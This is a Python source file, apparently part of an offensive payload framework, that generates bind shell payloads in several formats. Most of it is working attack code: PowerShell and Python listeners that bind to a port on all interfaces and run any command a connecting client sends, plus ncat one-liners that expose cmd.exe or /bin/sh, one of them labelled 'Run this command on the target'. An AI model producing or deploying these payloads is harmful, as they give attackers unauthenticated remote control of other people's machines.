"""
Bind Generator — Generate bind shell payloads
"""

import os
import base64
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class BindConfig(StagerConfig):
    """Bind shell configuration"""
    bind_port: int = 4444
    platform: str = "windows"
    use_ssl: bool = False


class BindGenerator:
    """
    Generate bind shell payloads in multiple formats
    
    Supports:
    - PowerShell
    - Python
    - Netcat
    - Ncat
    - Custom
    """
    
    def __init__(self, config: Optional[BindConfig] = None):
        self.config = config or BindConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[BindConfig] = None) -> Tuple[str, str]:
        """
        Generate a bind shell payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        if self.config.format.value == "ps1":
            return self._generate_ps1()
        elif self.config.format.value == "py":
            return self._generate_python()
        elif self.config.format.value == "exe":
            return self._generate_exe()
        else:
            return self._generate_generic()
    
    def _generate_ps1(self) -> Tuple[str, str]:
        """Generate PowerShell bind shell"""
        port = self.config.bind_port
        
        code = f'''
$port = {port}
$listener = New-Object System.Net.Sockets.TcpListener('0.0.0.0', $port)
$listener.Start()
Write-Host "[*] Listening on port $port"

while($true) {{
    $client = $listener.AcceptTcpClient()
    $stream = $client.GetStream()
    $writer = New-Object System.IO.StreamWriter($stream)
    $reader = New-Object System.IO.StreamReader($stream)
    $writer.WriteLine("[*] Connected to " + $client.Client.RemoteEndPoint.Address)
    $writer.Flush()
    
    while($stream.DataAvailable) {{
        $data = $reader.ReadLine()
        if ($data -eq "exit") {{
            $client.Close()
            break
        }}
        $result = & $data 2>&1 | Out-String
        $writer.WriteLine($result)
        $writer.Flush()
    }}
    $client.Close()
}}
'''
        return "bind_shell.ps1", code
    
    def _generate_python(self) -> Tuple[str, str]:
        """Generate Python bind shell"""
        port = self.config.bind_port
        
        code = f'''
import socket
import subprocess
import threading
import sys

PORT = {port}

def handle_client(client_sock, addr):
    try:
        client_sock.send(f"[*] Connected from {{addr[0]}}:{{addr[1]}}\\r\\n".encode())
        while True:
            data = client_sock.recv(4096)
            if not data:
                break
            cmd = data.decode().strip()
            if cmd.lower() == 'exit':
                break
            try:
                proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                stdout, stderr = proc.communicate()
                client_sock.send(stdout + stderr + b"\\r\\n")
            except Exception as e:
                client_sock.send(str(e).encode() + b"\\r\\n")
    except:
        pass
    finally:
        client_sock.close()

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.bind(('0.0.0.0', PORT))
sock.listen(5)

print(f"[*] Listening on port {{PORT}}")

while True:
    client, addr = sock.accept()
    threading.Thread(target=handle_client, args=(client, addr)).start()
'''
        return "bind_shell.py", code
    
    def _generate_exe(self) -> Tuple[str, str]:
        """Generate executable bind shell"""
        return "bind_shell.exe", "# Executable placeholder - compile with: ncat -lvnp %d -e cmd.exe" % self.config.bind_port
    
    def _generate_generic(self) -> Tuple[str, str]:
        """Generate generic bind shell"""
        port = self.config.bind_port
        
        if self.config.platform == "windows":
            cmd = f'ncat -lvnp {port} -e cmd.exe'
        else:
            cmd = f'ncat -lvnp {port} -e /bin/sh'
        
        return f"bind_shell_{port}.txt", f"# Run this command on the target:\n{cmd}"
